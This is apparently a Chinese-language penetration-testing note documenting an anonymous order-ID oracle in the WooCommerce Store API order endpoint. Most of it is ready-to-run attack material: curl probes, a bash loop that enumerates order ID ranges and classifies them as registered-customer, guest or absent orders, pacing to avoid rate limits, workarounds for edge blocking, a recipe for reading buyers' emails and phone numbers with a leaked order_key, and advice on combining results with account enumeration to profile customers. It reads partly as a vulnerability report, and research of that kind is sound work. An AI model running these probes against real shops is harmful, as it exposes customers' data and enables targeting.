# WooCommerce Store API 订单端点：匿名四态判定（订单 ID → 客户归属分类预言机）+ 持 order_key 读单
# 归类：info-leak（订单 ID 客户归属分类 oracle，不是 IDOR —— 内容读取仍需 order_key + 建单 email）
# 前置：WP + WooCommerce，Store API /wc/store/v1/ 未禁用；零 Cookie / 零 Authorization / 无 order_key
# 判据以 body 的 code/message 为准；下面的字节数是本类目标实测参考值，站点语言/i18n 不同会变

T="https://<target>"
B="$T/wp-json/wc/store/v1/order"
# 通路备用：/wp-json/ 被边缘层打 520/404 时，改
#   B="$T/?rest_route=/wc/store/v1/order"
# _envelope=1 建议始终携带：本类目标的边缘规则会改写/拦截无 envelope 的订单路径

## 0. 可达性自证（先做，否则阴性结论作废）
curl -sk -m 20 "$T/wp-links-opml.php" -o /dev/null -w 'gate %{http_code} %{size_download}\n'   # 期望 2xx / 小文件
curl -sk -o /dev/null -w 'cart %{http_code}\n' "$T/wp-json/wc/store/v1/cart"                   # 期望 200
# cart 非 200、或首页返回 403 "Attention Required" = 出口/边缘拦截，换出口重来
# 全 404 + rest_no_route = Store API 被插件/安全策略关掉，本条不适用

## 1. 四态判据（全部匿名、无 key）
# 态1 不存在 —— 128B（本类目标）
curl -sk "$B/1?_envelope=1"
# 200 {"body":{"code":"woocommerce_rest_invalid_order","message":"Invalid order ID.","data":{"status":404}},"status":404}

# 态2 存在但无客户归属（访客单），或 key 不匹配 —— 144B
curl -sk "$B/23100?key=garbage&billing_email=buyer%40example.com&_envelope=1"
# 200 {"code":"woocommerce_rest_invalid_order","message":"Invalid order ID or key provided.","data":{"status":401}}

# 态3 ★核心：存在且已绑定注册客户 —— 153B
#   归属判决发生在 order_key 校验之前，与 key / billing_email 取值完全无关
curl -sk "$B/20000?key=x&billing_email=admin%40example.com&_envelope=1"
# 200 {"body":{"code":"woocommerce_rest_invalid_user","message":"This order belongs to a different customer.","data":{"status":401}},"status":401}
# 等价复现（恒 153B，证明只与 id 有关）：换任意真 key / 换任意 email / key[]=x 数组注入 /
#   key=&billing_email= 双空 / _method=GET（POST 方法覆盖）/ 加 customer_id=0&user_id=0 / 附公开 cart nonce

# 态4 key 正确但 billing_email 不匹配 —— 150B
curl -sk "$B/<id>?key=<REAL_ORDER_KEY>&billing_email=wrong%40example.com&_envelope=1"
# 200 {"code":"woocommerce_rest_invalid_billing_email","message":"Invalid billing email provided."}

# 补充：key 对但缺 billing_email → 145B "No billing email provided."（email 为必需项）

## 2. 批量枚举（分出「注册客户单 / 访客单 / 不存在」）
PROBE_EMAIL='buyer%40example.com'
scan() {
  for id in $(seq "$1" "$2"); do
    f=$(mktemp)
    curl -sk -o "$f" -w '%{http_code}' "$B/$id?key=x&billing_email=$PROBE_EMAIL&_envelope=1" >/dev/null
    sz=$(wc -c < "$f"); msg=$(tr -d '\n' < "$f")
    case "$msg" in
      *invalid_user*"different customer"*)   echo "$id REGISTERED";;
      *invalid_billing_email*)               echo "$id KEY_OK_EMAIL_WRONG";;
      *"Invalid order ID or key provided"*)  echo "$id GUEST_OR_BADKEY";;
      *"Invalid order ID."*)                 echo "$id ABSENT";;
      *)                                     echo "$id OTHER($sz) ${msg:0:120}";;
    esac
    rm -f "$f"; sleep 3
  done
}
# 先用已知存在 / 已知不存在的单号校准，再放大区间；单批几十发，串行 >=3s
scan 20000 20020
# 字节数速查（该目标实测）：128 ABSENT / 144 GUEST_OR_BADKEY / 150 KEY_OK_EMAIL_WRONG / 153 REGISTERED

## 3. 持 order_key 时的读单（同一端点，内容面）
curl -sk "$B/<id>?key=<wc_order_xxx>&billing_email=<建单邮箱>&_envelope=1"
# 200 / ~2KB：
# {"body":{"id":23896,"status":"trash",
#   "items":[{"key":"wc_order_xxx","id":22468,"quantity":1,"name":"<商品名，可能含手机号>",
#             "item_data":[],"variation":[],"prices":{"price":""},"totals":{"line_total":"43"}}],
#   "totals":{"total_price":"43","total_items":"43","currency_code":"USD"},
#   "billing_address":{"country":"PH","email":"<买家邮箱>","phone":"<手机号>"},
#   "needs_payment":false},"status":200}
# 响应头参考：x-bc-cache: MISS / cf-cache-status: DYNAMIC（非缓存伪造；若见 HIT 需重测排除缓存）
# 注意：items[].item_data / variation / prices.price 为空 → 本端点不携带卡码/兑换码，
#       交付物仍在订单页 HTML 的卡码区块或后台发卡接口，读单链只解决 PII/订单结构

## 4. 访问控制边界（务必写进报告，避免误报 IDOR）
# · 三要素强绑定：id + 真 order_key（wc_order_ 前缀 32 字符）+ 建单 billing_email
#   跨单配 key → 144B invalid_order；同单错 email → 150B invalid_billing_email；
#   无 key 只带 email、key 空串 → 144B；key 改末位/全大写/去 wc_order_ 前缀/截断 → 全部 144B
# · id 走整数归一化：前导零 023896 等同 23896（枚举不受格式限制）
# · email / key 被 trim 且大小写不敏感（仍命中说明是归一化，不是绕过）
# · 数组注入、_method=GET、customer_id/user_id 附加、公开 nonce、?rest_route= 改写 —— 均不改变 153B 判决
# → 泄露面 = 「订单 ID 的客户归属分类」+「持 key 者的结构化订单 JSON」，不是任意读他人订单

## 5. 影响与衔接
# · 匿名注册客户归属枚举：可量化注册客户下单量/业务活跃度，挑高价值目标；
#   与同站账号枚举端点（如 account/status 的 sign_in/create 二态）拼客户画像
# · PII 放大器：任何 order_key 泄露途径（建单接口明文回包、日志、Referer、截图、邮件通知）
#   都能被本端点一次性兑换成结构化订单 JSON（1.9KB 级，比完整订单页 HTML 轻两个数量级、无前端渲染依赖）
# · 实现缺陷本质：订单归属判断被放在 order_key 校验之前（auth check ordering），
#   正确实现应在 key 校验通过后才进入归属比较

## 6. 常见失败原因
# · 全量 404 rest_no_route → Store API 未启用/被安全插件禁用
# · 全量 403 且 body 是 WAF 页面 → 边缘拦截，别只看状态码，要看 body 里的 code 字段
# · 全量同一响应（401/403 无分叉）→ 该版本对匿名一律同形，oracle 不成立
# · 不带 _envelope 被 nginx 改写 404/1662B（本类目标），加上即恢复
# · 连续请求后状态漂移 → 触发限速，放慢到 >=4s 并重做阴性对照
# · 判定漂移时先复核：同一条 153B 单号重放 2~3 次应稳定；真实访客单应稳定 144B

## 7. 证伪条件（任一成立则本条判据不成立）
# ① 已知 153B 的单号重放变 144B/128B → 「已绑定注册客户」第三态不成立
# ② 真实访客单重放变 153B → 144B/153B 不能区分归属
# ③ 200/2KB 读单被证实为缓存伪造（出现 x-bc-cache: HIT 或 cf-cache-status: HIT）
# ④ 去掉 billing_email 仍返回订单 JSON → email 非必需，三要素绑定结论要改